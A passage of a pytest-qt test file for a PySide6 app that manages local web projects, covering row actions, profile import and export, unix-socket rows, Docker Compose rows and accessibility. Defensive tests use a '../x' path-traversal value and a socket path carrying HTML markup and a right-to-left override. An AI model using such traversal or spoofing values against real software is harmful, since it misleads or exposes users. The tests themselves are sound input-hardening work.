    assert _entries(row) == before


def test_an_open_file_entry_opens_the_resolved_path(qtbot, built, tmp_path) -> None:
    """INV-4 of LWSM-1029, window half: the path opened is the one checked."""
    from PySide6.QtCore import QUrl

    project = tmp_path / "proj"
    (project / "docs").mkdir(parents=True)
    (project / "docs" / "notes.md").write_text("x", encoding="utf-8")
    (project / "notes").symlink_to(project / "docs" / "notes.md")
    rec = dataclasses.replace(
        record("proj", None),
        path=project,
        actions=(_action_text(label="Notes", kind="open_file", path="notes"),),
    )
    opened: list = []
    controller = build_controller(built, [rec], FakeProbe())
    window = MainWindow(
        controller, Theme.default(), [], open_url=lambda url: opened.append(url) or True
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    _entries(window._rows[project])[0].trigger()

    assert opened == [
        QUrl.fromLocalFile(str((project / "docs" / "notes.md").resolve()))
    ]


def test_a_refused_file_opens_nothing_and_says_why(qtbot, built, tmp_path) -> None:
    """INV-4 of LWSM-1029: a path outside the project is never opened."""
    project = tmp_path / "proj"
    project.mkdir()
    rec = dataclasses.replace(
        record("proj", None),
        path=project,
        actions=(_action_text(label="Out", kind="open_file", path="../x"),),
    )
    (tmp_path / "x").write_text("x", encoding="utf-8")
    opened: list = []
    controller = build_controller(built, [rec], FakeProbe())
    window = MainWindow(
        controller, Theme.default(), [], open_url=lambda url: opened.append(url) or True
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    _entries(window._rows[project])[0].trigger()

    assert opened == []
    assert "outside the project" in message_of(window)


def test_a_page_entry_opens_on_the_project_s_port(qtbot, built) -> None:
    """INV-3 of LWSM-1029, on screen: the port is the row's Open port."""
    rec = dataclasses.replace(
        record("a", 5005),
        actions=(
            _action_text(
                label="Admin",
                kind="open_url",
                url="http://localhost/admin",
                with_port=True,
            ),
        ),
    )
    opened: list = []
    controller = build_controller(built, [rec], FakeProbe(5005), managed=[rec.path])
    window = MainWindow(
        controller, Theme.default(), [], open_url=lambda url: opened.append(url) or True
    )
    qtbot.addWidget(window)
    with qtbot.waitSignal(controller.projects_changed, timeout=2000):
        controller.poll_once()

    _entries(window._rows[rec.path])[0].trigger()

    assert [url.toString() for url in opened] == ["http://localhost:5005/admin"]


def test_saving_the_window_writes_the_actions_and_confirms_new_commands(
    qtbot, built
) -> None:
    """§ 4.8: Save writes through `_write_records` and confirms what it added."""
    from lwsm import actions as actions_module

    rec = record("a", None)
    new = actions_module.RunCommand("Refresh", ("python3", "refresh.py"))
    controller = build_controller(built, [rec], FakeProbe(), managed=[])
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        edit_actions=lambda path, name, current: (new,),
    )
    qtbot.addWidget(window)

    window.edit_custom_actions(rec.path)

    (saved,) = controller.records()
    assert actions_module.parse(saved.actions)[0].argv == ("python3", "refresh.py")
    trust = controller._supervisor.trust
    assert trust.commands == [
        (rec.path, actions_module.command_fingerprint(rec.path, new.argv))
    ]


def test_saving_confirms_no_command_the_user_did_not_change(qtbot, built) -> None:
    """§ 4.7 of LWSM-1029: a new label, on a command that came from a hand edit
    or whose script changed since, is not a yes to that command."""
    from lwsm import actions as actions_module

    argv = ["python3", "refresh.py"]
    rec = dataclasses.replace(
        record("a", None),
        actions=(_action_text(label="Old", kind="run_command", argv=argv),),
    )
    renamed = actions_module.RunCommand("New", tuple(argv))
    controller = build_controller(built, [rec], FakeProbe(), managed=[])
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        edit_actions=lambda path, name, current: (renamed,),
    )
    qtbot.addWidget(window)

    window.edit_custom_actions(rec.path)

    (saved,) = controller.records()
    assert actions_module.parse(saved.actions)[0].label == "New"
    assert controller._supervisor.trust.commands == []


@pytest.mark.parametrize("route", ["the question", "the window"])
def test_a_command_s_yes_that_was_not_saved_says_so(
    qtbot, built, tmp_path, route
) -> None:
    """§ 6 of LWSM-1029: as for a launcher, the reason is on the row."""
    from lwsm import actions as actions_module

    window, controller, supervisor, project, argv, trust_path = _command_window(
        qtbot, built, tmp_path, [True], []
    )
    # A folder where the file goes: it cannot be replaced by a file.
    trust_path.mkdir()
    (trust_path / "x").touch()
    try:
        if route == "the question":
            with qtbot.waitSignal(controller.command_finished, timeout=10000):
                _entries(window._rows[project])[0].trigger()
        else:
            new = actions_module.RunCommand("New", ("true",))
            window._edit_actions = lambda path, name, current: (new,)
            window.edit_custom_actions(project)
        said = window._rows[project]._error.text()
        assert "will ask again after the app restarts" in said
    finally:
        supervisor.close()


# --- LWSM-1314: the row menu's Start command… ---------------------------------


@pytest.mark.parametrize(
    ("answer", "override", "message"),
    [
        ("python3 app.py", "python3 app.py", "a uses your command from its next start"),
        ("", None, "a uses its detected command from its next start"),
        (None, "./mine.sh", ""),
    ],
    ids=["your command", "back to detected", "cancelled"],
)
def test_the_menu_sets_the_start_command(
    qtbot, built, tmp_path, monkeypatch, answer, override, message
) -> None:
    """Saved through `_write_records`, so it survives a restart; a changed
    command forgets the start time learned from the old one. Cancel saves
    nothing."""
    saves: list = []
    before = dataclasses.replace(
        record("a", 3000),
        argv=("./start.sh",),
        launcher_override="./mine.sh",
        usual_start_seconds=4,
    )
    window, controller = browser_window(qtbot, built, tmp_path, [before], saves)
    asked: list[ProjectRecord] = []

    def ask(shown: ProjectRecord) -> str | None:
        asked.append(shown)
        return answer

    monkeypatch.setattr(window, "_ask_start_command", ask)
    row_named(window, "a").start_command_action.trigger()

    assert asked == [before]
    after = controller.records()[0]
    assert after.launcher_override == override
    assert message_of(window) == message
    if answer is None:
        assert after == before
        assert not saves
    else:
        assert after.usual_start_seconds is None
        assert saves[-1][1][0].launcher_override == override


def test_the_start_command_window_is_given_the_detected_and_the_chosen(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Every other test replaces `_ask_start_command`, so this one reads what
    the modal window is actually handed."""
    shown = dataclasses.replace(
        record("a", 3000),
        argv=("./start.sh",),
        launcher_override="node app.js",
        unit="a.service",
    )
    window, _ = browser_window(qtbot, built, tmp_path, [shown])
    built_with: list[tuple] = []

    class Recording:
        def __init__(self, *args) -> None:
            built_with.append(args[:5])

        def chosen(self) -> str:
            return "node other.js"

    monkeypatch.setattr(mainwindow, "StartCommandDialog", Recording)
    monkeypatch.setattr(
        mainwindow, "_answered", lambda _d: mainwindow.QDialog.DialogCode.Accepted
    )

    assert window._ask_start_command(shown) == "node other.js"
    assert built_with == [
        (shown.path, "a", ("./start.sh",), "node app.js", "a.service")
    ]


# --- LWSM-1558: preferences and scan folders in the profile -------------------


def write_profile_with(tmp_path: Path, projects: list[dict], **extras: object) -> Path:
    profile = tmp_path / "profile.json"
    profile.write_text(
        json.dumps({"schema_version": 1, "projects": projects, **extras}),
        encoding="utf-8",
    )
    return profile


class ExtrasSeams:
    """The question and the apply seam, recording every call.

    The question records rather than failing the test when it should not have
    been asked: it runs inside a menu slot, where an exception is swallowed
    (`docs/claude/traps.md`)."""

    def __init__(self, answers: tuple[bool, ...] = ()) -> None:
        self.answers = list(answers)
        self.asked = 0
        self.applied: list[tuple[profile_module.ProfileExtras, bool]] = []
        self.on_disk: Mapping[str, tuple[str, bool]] | None = None

    def ask(self, _extras: profile_module.ProfileExtras) -> bool:
        self.asked += 1
        return self.answers.pop(0) if self.answers else False

    def apply(
        self,
        extras: profile_module.ProfileExtras,
        use: bool,
        on_disk: Mapping[str, tuple[str, bool]],
    ) -> str:
        self.on_disk = on_disk
        self.applied.append((extras, use))
        return "Extras applied."

    def kwargs(self) -> dict:
        return {
            "confirm_profile_preferences": self.ask,
            "apply_profile_extras": self.apply,
        }


PROFILE_PREFERENCES = {"theme": "graphite", "text_scale": 150}


def test_a_profile_without_extras_imports_as_before(qtbot, built, tmp_path) -> None:
    """LWSM-1558 INV-2. Dies on asking whenever a profile loads, rather than
    when it holds preferences, and on handing the apply seam a 0.7.0 file."""
    seams = ExtrasSeams()
    saves: list = []
    profile = write_profile(tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}])
    window, controller = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        saves=saves,
        **seams.kwargs(),
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "Import:" in message_of(window), timeout=3000)

    assert controller.records()[0].name == "a-from-profile"
    assert seams.asked == 0
    assert seams.applied == []
    assert "Extras applied." not in message_of(window)


@pytest.mark.parametrize(
    ("extras", "fragment"),
    [
        ({"preferences": {"text_scale": 130}}, "text_scale"),
        ({"preferences": {"geometry": [0, 0, 800, 600]}}, "geometry"),
        ({"scan_roots": ["relative/folder"]}, "relative/folder"),
    ],
    ids=["text_scale", "geometry", "relative"],
)
def test_a_profile_with_refused_extras_imports_nothing(
    qtbot, built, tmp_path, monkeypatch, extras: dict, fragment: str
) -> None:
    """LWSM-1558 INV-4. Dies on reading the extras after the merge starts, or
    on refusing only the extras and importing the projects."""
    merges: list = []
    real = registry.merge_imported

    def recording(stored, imported):
        merges.append(imported)
        return real(stored, imported)

    monkeypatch.setattr(registry, "merge_imported", recording)
    seams = ExtrasSeams()
    saves: list = []
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a-from-profile"}], **extras
    )
    window, controller = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        saves=saves,
        **seams.kwargs(),
    )
    before = controller.records()

    window._import_action.trigger()
    for _ in range(3):
        qtbot.wait(20)

    assert merges == []
    assert saves == []
    assert controller.records() == before
    assert seams.asked == 0
    assert seams.applied == []
    assert "Profile not loaded" in message_of(window)
    assert fragment in message_of(window)
    # Nothing is used at all, so no "using the default" (review 2026-12-07 F3).
    assert "using" not in message_of(window)


def test_preferences_change_only_when_the_user_says_yes(qtbot, built, tmp_path) -> None:
    """LWSM-1558 INV-5, the window's half: the answer is asked once per
    import and handed to the apply seam, No first and then Yes. The projects
    import either way; the second import needs no write and still applies."""
    seams = ExtrasSeams(answers=(False, True))
    saves: list = []
    profile = write_profile_with(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile"}],
        preferences=PROFILE_PREFERENCES,
        scan_roots=[str(tmp_path)],
    )
    window, controller = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        saves=saves,
        **seams.kwargs(),
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(seams.applied) == 1, timeout=3000)
    assert controller.records()[0].name == "a-from-profile"
    assert "Extras applied." in message_of(window)
    qtbot.waitUntil(window._import_action.isEnabled, timeout=3000)
    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(seams.applied) == 2, timeout=3000)

    assert seams.asked == 2
    assert [use for _, use in seams.applied] == [False, True]
    extras = seams.applied[0][0]
    assert extras.preferences == {"theme": "graphite", "text_scale": 150}
    assert extras.scan_roots == (tmp_path,)


def test_a_profile_with_folders_only_asks_nothing(qtbot, built, tmp_path) -> None:
    """The question is about preferences, so a profile with none asks nothing,
    and its folders still reach the apply seam."""
    seams = ExtrasSeams()
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], scan_roots=[str(tmp_path)]
    )
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seams.kwargs()
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(seams.applied) == 1, timeout=3000)

    assert seams.asked == 0
    assert seams.applied[0][1] is False
    assert seams.on_disk is not None
    assert seams.on_disk[str(tmp_path)] == (str(tmp_path.resolve()), True)


def test_an_import_asks_for_its_folders_off_the_window_s_thread(
    qtbot, built, tmp_path, dead_mount, monkeypatch
) -> None:
    """LWSM-1638. The window waited there itself, two seconds and no more, so a
    folder on a sleeping disk was left out. It answers clicks meanwhile."""
    monkeypatch.setattr(profile_module, "FOLDER_SECONDS", 0.5, raising=False)
    seams = ExtrasSeams()
    sites = f"{dead_mount.path}/sites"
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], scan_roots=[sites]
    )
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seams.kwargs()
    )
    ticks: list[None] = []
    timer = QTimer(window)
    timer.timeout.connect(lambda: ticks.append(None))
    timer.start(20)

    window._import_action.trigger()
    qtbot.waitUntil(lambda: len(seams.applied) == 1, timeout=5000)

    assert seams.on_disk is not None
    assert sites not in seams.on_disk
    assert len(ticks) > 5
    assert dead_mount.held == []


def test_closing_the_window_during_the_question_abandons_the_import(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Spec § 6: the import is abandoned before the merge starts."""
    merges: list = []
    monkeypatch.setattr(
        registry, "merge_imported", lambda stored, imported: merges.append(imported)
    )
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    applied: list = []

    def closing(_extras) -> bool:
        window.shutdown()
        return True

    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        confirm_profile_preferences=closing,
        apply_profile_extras=lambda extras, use, on_disk: applied.append(use) or "",
    )

    window._import_action.trigger()
    for _ in range(3):
        qtbot.wait(20)

    assert merges == []
    assert applied == []


def test_extras_are_not_applied_when_the_merge_fails(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """LWSM-1558 INV-8, through `_on_import_failed`."""

    def broken(_stored, _imported):
        raise OSError("the share went away")

    monkeypatch.setattr(registry, "merge_imported", broken)
    seams = ExtrasSeams(answers=(True,))
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seams.kwargs()
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "Profile not loaded" in message_of(window), timeout=3000)

    assert seams.applied == []


def test_extras_are_not_applied_when_applying_the_merge_raises(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1558 INV-8, an `_apply_merge` that raises."""
    seams = ExtrasSeams(answers=(True,))
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seams.kwargs()
    )

    def boom(*_args, **_kwargs):
        raise ValueError("merge exploded")

    window._apply_merge = boom

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "merge exploded" in message_of(window), timeout=3000)

    assert seams.applied == []


def test_extras_are_not_applied_when_the_project_list_save_is_refused(
    qtbot, built, tmp_path
) -> None:
    """LWSM-1558 INV-8, a refused save: `_write_records` catches it and
    returns only a message, so it must also say the save was refused."""
    seams = ExtrasSeams(answers=(True,))
    profile = write_profile_with(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile"}],
        preferences=PROFILE_PREFERENCES,
    )
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        save_raises=registry.RegistryError("the disk is full"),
        **seams.kwargs(),
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "the disk is full" in message_of(window), timeout=3000)

    assert seams.applied == []


def test_export_writes_what_the_extras_seam_gives(qtbot, built, tmp_path) -> None:
    """Spec § 4.4: the two keys come from the `profile_extras` seam."""
    saved = tmp_path / "saved.json"
    pairs = profile_module.extras_payload(
        dataclasses.replace(Settings(), theme="graphite"), (tmp_path,)
    )
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_save=str(saved),
        profile_extras=lambda: pairs,
    )

    window._export_action.trigger()

    document = json.loads(saved.read_text(encoding="utf-8"))
    assert document["preferences"]["theme"] == "graphite"
    assert document["scan_roots"] == [str(tmp_path)]


def test_an_export_refused_by_the_extras_seam_says_so(qtbot, built, tmp_path) -> None:
    saved = tmp_path / "saved.json"

    def too_many():
        raise registry.RegistryError("not exporting 65 scan folders")

    window, _ = profile_window(
        qtbot, built, two_rows(), tmp_path, to_save=str(saved), profile_extras=too_many
    )

    window._export_action.trigger()

    assert not saved.exists()
    assert "65 scan folders" in message_of(window)


def test_a_refused_project_list_save_says_the_extras_were_not_applied(
    qtbot, built, tmp_path
) -> None:
    """Review 2026-12-07 F5: the preferences the user said yes to did not
    load either, and the message says so rather than leaving it to inference."""
    seams = ExtrasSeams(answers=(True,))
    profile = write_profile_with(
        tmp_path,
        [{"path": "/srv/a", "name": "a-from-profile"}],
        preferences=PROFILE_PREFERENCES,
    )
    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        save_raises=registry.RegistryError("the disk is full"),
        **seams.kwargs(),
    )

    window._import_action.trigger()
    qtbot.waitUntil(lambda: "the disk is full" in message_of(window), timeout=3000)

    assert seams.applied == []
    assert "preferences and scan folders were not applied" in message_of(window)


def test_a_merge_begun_during_the_question_says_the_import_did_not_run(
    qtbot, built, tmp_path, monkeypatch
) -> None:
    """Review 2026-12-07 F5: a Yes dropped because a merge began while the
    question was open is said, not silent."""
    merges: list = []
    monkeypatch.setattr(
        registry, "merge_imported", lambda stored, imported: merges.append(imported)
    )
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    applied: list = []

    def busy(_extras) -> bool:
        window._rescan_in_flight = True
        return True

    window, _ = profile_window(
        qtbot,
        built,
        two_rows(),
        tmp_path,
        to_open=str(profile),
        confirm_profile_preferences=busy,
        apply_profile_extras=lambda extras, use, on_disk: applied.append(use) or "",
    )

    try:
        window._import_action.trigger()
        message = message_of(window)
    finally:
        window._rescan_in_flight = False

    assert merges == []
    assert applied == []
    assert "Profile not loaded" in message, message


@pytest.mark.parametrize("broken", ["reader", "question"])
def test_an_extras_bug_is_logged_and_named_as_internal(
    qtbot, built, tmp_path, caplog, monkeypatch, broken: str
) -> None:
    """Review 2026-12-07 F8: reading the extras and asking the question sit
    in the menu slot too, which drops what escapes it."""

    def boom(*_args, **_kwargs):
        raise TypeError("a bug, not a bad file")

    seams = ExtrasSeams(answers=(True,))
    seam_kwargs = seams.kwargs()
    if broken == "reader":
        monkeypatch.setattr(profile_module, "read_extras", boom)
    else:
        seam_kwargs["confirm_profile_preferences"] = boom
    profile = write_profile_with(
        tmp_path, [{"path": "/srv/a", "name": "a"}], preferences=PROFILE_PREFERENCES
    )
    window, controller = profile_window(
        qtbot, built, two_rows(), tmp_path, to_open=str(profile), **seam_kwargs
    )
    before = controller.records()

    with caplog.at_level(logging.WARNING, logger="lwsm.mainwindow"):
        window._import_action.trigger()

    message = message_of(window)
    assert "Profile not loaded" in message, message
    assert "internal error" in message, message
    assert "a bug, not a bad file" not in message, message
    assert any(r.exc_info and r.exc_info[0] is TypeError for r in caplog.records)
    assert controller.records() == before
    assert seams.applied == []
    assert window._import_action.isEnabled()


# --- LWSM-1020: a project on a unix socket ------------------------------------

SOCKET = "/run/user/1000/some/long/folder/for/a/site/site.sock"


def on_socket(name: str = "a", port: int | None = 5005, **changes) -> ProjectRecord:
    return dataclasses.replace(record(name, port), socket_path=SOCKET, **changes)


def socket_row(status: ProjectStatus = ProjectStatus.RUNNING, **view) -> ProjectRow:
    # `effective_port` None, as the controller builds a socket project's row.
    return _row_with((), status=status, effective_port=None, socket_path=SOCKET, **view)


def test_a_socket_row_shows_its_path_and_cannot_open(qtbot) -> None:
    """INV-9 of LWSM-1020. Dies on Open enabled by `running` alone. The whole
    path is in the tooltip and is spoken: the cell elides a long one."""
    row = socket_row(managed=True)
    qtbot.addWidget(row)
    why = "This project serves on a unix socket, which a browser cannot open"

    assert row._port.text() == SOCKET
    assert f"socket {SOCKET}" in row.accessibleName()
    assert "port" not in row.accessibleName()
    assert f"Serves on the socket {SOCKET}." in row._port.toolTip()
    assert not row.open_button.isEnabled()
    assert why in row.open_button.toolTip()
    assert row.open_button.accessibleDescription() == why
    assert row.stop_button.isEnabled() and row.restart_button.isEnabled()

    row.update_from(
        dataclasses.replace(row._view, socket_path=None, effective_port=5005)
    )
    assert row.open_button.isEnabled()
    assert why not in row.open_button.toolTip()
    assert "5005" in row._port.text() and SOCKET not in row._port.text()


def test_a_foreign_socket_row_says_socket_on_stop_and_why_not_on_open(qtbot) -> None:
    """§ 4.6 of LWSM-1020: Open keeps its own reason on every socket row."""
    row = socket_row(ProjectStatus.RUNNING_FOREIGN)
    qtbot.addWidget(row)

    assert "holding the socket" in row.stop_button.toolTip()
    assert "browser cannot open" in row.open_button.toolTip()


def test_a_long_socket_path_is_elided_and_widens_no_column(qtbot, built) -> None:
    """The port column is shared by every row, so one long path drawn whole
    would push each row's buttons out of a magnifier's lens. The end is kept,
    since it names the file, and the text size decides the room."""
    from lwsm.ports import PortSnapshot

    window, controller = window_for(
        qtbot, built, [on_socket("a"), record("b", 65535)], FakeProbe()
    )
    window.show()
    controller._on_snapshot(PortSnapshot(frozenset()))
    window._align_columns()
    cell = row_named(window, "a")._port
    plain = row_named(window, "b")._port

    assert cell.text().startswith("…") and cell.text().endswith(".sock"), cell.text()
    assert cell.text_width() == plain.widest_port_line()
    assert cell.fontMetrics().horizontalAdvance(cell.text()) <= cell.width()
    assert SOCKET in cell.toolTip()

    # Not a ratchet: the width asked for is the whole path's every time.
    before = cell.text()
    window._align_columns()
    window._align_columns()
    assert cell.text() == before


@pytest.mark.parametrize(
    ("typed", "stored_path", "message"),
    [
        (None, "/run/before.sock", None),
        ("  /run/new.sock ", "/run/new.sock", "a is tracked by its socket"),
        ("", None, "a is tracked by its port again"),
        (
            "new.sock",
            "/run/before.sock",
            "A socket path starts with / and is at most 107 bytes",
        ),
        (
            "/" + "a" * 107,
            "/run/before.sock",
            "A socket path starts with / and is at most 107 bytes",
        ),
    ],
    ids=["cancelled", "set", "cleared", "relative", "too long"],
)
def test_the_socket_path_is_set_from_the_row_menu(
    qtbot, built, tmp_path, monkeypatch, typed, stored_path, message
) -> None:
    """§ 4.2 of LWSM-1020: one field written and no other, and a path the
    loader would refuse refused before it is saved."""
    saves: list = []
    before = dataclasses.replace(record("a", 3000), socket_path="/run/before.sock")
    window, controller = browser_window(qtbot, built, tmp_path, [before], saves)
    asked: list[tuple[str, str]] = []

    def ask(name: str, current: str) -> str | None:
        asked.append((name, current))
        return typed

    monkeypatch.setattr(window, "_ask_socket_path", ask)
    row_named(window, "a").socket_path_action.trigger()

    assert asked == [("a", "/run/before.sock")]
    assert controller.records()[0] == dataclasses.replace(
        before, socket_path=stored_path
    )
    assert bool(saves) is (stored_path != "/run/before.sock")
    if message is not None:
        assert message_of(window).startswith(message)


def test_the_port_cannot_be_changed_while_a_socket_decides(qtbot) -> None:
    """A port saved there would be used by nothing, and *Change port…* says
    otherwise."""
    row = socket_row()
    qtbot.addWidget(row)
    assert not row.change_port_action.isEnabled()
    assert row.socket_path_action.isEnabled()

    row.update_from(dataclasses.replace(row._view, socket_path=None))
    assert row.change_port_action.isEnabled()


def test_the_disclosure_names_the_socket(qtbot, built, monkeypatch) -> None:
    """INV-9 of LWSM-1020, in both dialogs a foreign holder is shown in."""
    from PySide6.QtWidgets import QDialog, QLabel, QMessageBox

    from lwsm.service import Holder

    window, _ = window_for(
        qtbot, built, [on_socket("a"), record("b", 5006)], FakeProbe()
    )
    seen: list[str] = []

    def disclosed(box: QMessageBox) -> QMessageBox.StandardButton:
        seen.append(box.text())
        return QMessageBox.StandardButton.No

    def confirmed(dialog: QDialog) -> int:
        seen.append(dialog.findChild(QLabel).text())
        return QDialog.DialogCode.Rejected

    monkeypatch.setattr(QMessageBox, "exec", disclosed)
    monkeypatch.setattr(QDialog, "exec", confirmed)
    tree = _foreign_tree((9999, 1.0))
    for name in ("a", "b"):
        path = Path(f"/srv/{name}")
        window._disclose_dialog(path, Holder(pid=4242))
        for changes in (0, 1, 2):
            window._confirm_tree_dialog(path, tree, changes)

    assert len(seen) == 8
    assert all("a's socket is" in text and "port" not in text for text in seen[:4])
    assert all("b's port is" in text and "socket" not in text for text in seen[4:])


def test_a_hostile_socket_path_is_shown_as_plain_text(qtbot) -> None:
    """The loader takes any character but a control one, so a path can hold
    markup and a right-to-left override."""
    hostile = "/run/<b>x</b>\N{RIGHT-TO-LEFT OVERRIDE}kcos.sock"
    row = _row_with((), effective_port=None, socket_path=hostile)
    qtbot.addWidget(row)

    assert row._port.textFormat() is Qt.TextFormat.PlainText
    for shown in (row._port.text(), row._port.toolTip(), row.accessibleName()):
        assert "\N{RIGHT-TO-LEFT OVERRIDE}" not in shown


def test_our_own_server_can_be_stopped_while_its_socket_cannot_be_read(qtbot) -> None:
    """LWSM-1020: `unknown` had every button but Start off, and Start only
    refused, so a server this app started could not be stopped by it."""
    row = socket_row(ProjectStatus.UNKNOWN, supervised=True)
    qtbot.addWidget(row)
    assert row.stop_button.isEnabled()
    assert not row.start_button.isEnabled()

    row.update_from(dataclasses.replace(row._view, supervised=False))
    assert not row.stop_button.isEnabled()
    assert row.start_button.isEnabled()


def test_our_own_server_can_be_stopped_while_nothing_is_known_of_it(qtbot) -> None:
    """LWSM-1635: with no port known, or before the first look, the row reads
    `unknown`. It offered a Start that was refused, and no Stop."""
    row = _row_with((), status=ProjectStatus.UNKNOWN, supervised=True)
    qtbot.addWidget(row)
    assert row.stop_button.isEnabled() and not row.start_button.isEnabled()


# --- LWSM-1628: a Docker Compose project's row --------------------------------


def test_stop_reaches_containers_whose_port_nobody_knows(qtbot) -> None:
    """LWSM-1628 § 4.6: they are up, so Stop is offered and Start is not."""
    row = _row_with((), status=ProjectStatus.UNKNOWN, supervised=True, in_docker=True)
    qtbot.addWidget(row)
    assert row.stop_button.isEnabled() and not row.start_button.isEnabled()

    row.update_from(dataclasses.replace(row._view, supervised=False))
    assert row.start_button.isEnabled() and not row.stop_button.isEnabled()


class _NoChildSupervisor(ManagingSupervisor):
    def compose_up_running(self, project: Path) -> bool:
        return False


@pytest.mark.parametrize(
    ("override", "status"),
    [
        (None, ProjectStatus.RUNNING),
        (8123, ProjectStatus.RUNNING_WRONG_PORT),
    ],
)
def test_a_compose_row_acts_with_no_disclosure(
    qtbot, built, tmp_path, override, status
) -> None:
    """LWSM-1628 § 4.6: its own containers serve it, so nothing about it is a
    stranger's, on the known port and on another. `docker-proxy` is root's, so a
    disclosure could name nobody."""
    folder = tmp_path / "site"
    one = ProjectRecord(
        path=folder, name="site", port=8080, argv=UP, port_override=override
    )
    controller = ProjectController(
        [one],
        FakeProbe(8080, *([override] if override else []), holder=None),
        _NoChildSupervisor(),
        docker=FakeDocker(container(folder)),
    )
    built.append(controller)
    asked: list = []
    opened: list[str] = []
    window = MainWindow(
        controller,
        Theme.default(),
        [],
        disclose=lambda path, holder: asked.append(path) or False,
        open_url=lambda url: opened.append(url.toString()) or True,
    )
    qtbot.addWidget(window)
    controller.poll_once()
    qtbot.waitUntil(lambda: controller.row(folder).status is status, timeout=3000)

    row = window._rows[folder]
    for button in (row.stop_button, row.restart_button, row.open_button):
        assert button.isEnabled()
        assert button.toolTip() == ""
    assert not row.start_button.isEnabled()

    window._open_project(folder)
    stopped: list = []
    controller.stop_project = lambda path, **_: stopped.append(path)
    window._stop_project(folder)

    assert asked == []
    assert opened == ["http://localhost:8080/"]
    assert stopped == [folder]


# --- LWSM-1637: the window under a magnifier ----------------------------------


def test_the_wheel_over_a_browser_box_scrolls_the_list_and_changes_nothing(
    qtbot, built, tmp_path, turn_wheel
) -> None:
    """It changed that project's browser and saved it, and the list stood still."""
    saves: list = []
    window, _ = browser_window(
        qtbot, built, tmp_path, [record(f"p{n}", 3000 + n) for n in range(30)], saves
    )
    with qtbot.waitExposed(window):
        window.show()
    bar = window._scroll.verticalScrollBar()
    assert bar.maximum() > 0, "precondition: the list overflows"
    box = window._ordered_rows()[1].browser_box
    assert box.count() > 1

    turn_wheel(box)
    assert box.currentIndex() == 0
    assert bar.value() > 0, "the list did not get the wheel"
    box.setFocus()
    turn_wheel(box)

    assert box.currentIndex() == 0
    assert saves == []


def _described(widget) -> str:
    """What a screen reader is given, not the property (the QComboBox trap)."""
    from PySide6.QtGui import QAccessible

    return QAccessible.queryAccessibleInterface(widget).text(
        QAccessible.Text.Description
    )


def test_a_cell_is_described_in_words_and_never_in_markup(
    qtbot, built, tmp_path
) -> None:
    """With no description set, Qt reads out the tooltip, which is escaped
    rich text."""
    long_name = "customer-dashboard-frontend-v2"
    records = [
        dataclasses.replace(record(long_name, 5005), port_override=5010),
        record("b", 5006),
    ]
    window, controller = browser_window(qtbot, built, tmp_path, records)
    row = window._ordered_rows()[0]
    view = controller.row(records[0].path)
    detail = mainwindow.port_detail(view)
    assert detail and row._port.toolTip(), "precondition: the port has a detail"
    assert row._name.toolTip(), "precondition: the name is cut"

    assert _described(row._port) == detail
    assert _described(row._name) == long_name

    row.update_from(running_with(view, FIGURE))
    assert _described(row._port).splitlines()[0] == detail
    assert "CPU" in _described(row._port)
    assert _described(window._ordered_rows()[1]._name) == ""


def test_holding_enter_acts_once(qtbot) -> None:
    """A held key repeats, so a start it made was stopped by its own repeat."""
    from PySide6.QtGui import QKeyEvent

    row = ProjectRow(running_row(managed=True), Theme.default())
    qtbot.addWidget(row)
    row.show()
    stops: list[bool] = []
    row.stop_button.clicked.connect(lambda: stops.append(True))
    row.setFocus()

    def press(repeat: bool) -> None:
        QApplication.sendEvent(
            row,
            QKeyEvent(
                QEvent.Type.KeyPress,
                Qt.Key.Key_Return,
                Qt.KeyboardModifier.NoModifier,
                "\r",
                repeat,
            ),
        )

    press(repeat=True)
    assert stops == []
    press(repeat=False)
    assert stops == [True]


def test_a_text_size_between_the_steps_leaves_no_step_ticked(
    qtbot, built, app_font
) -> None:
    window, _ = scaled_window(qtbot, built)
    window._text_size_actions[150].trigger()

    window.set_text_scale(130, remember=False)

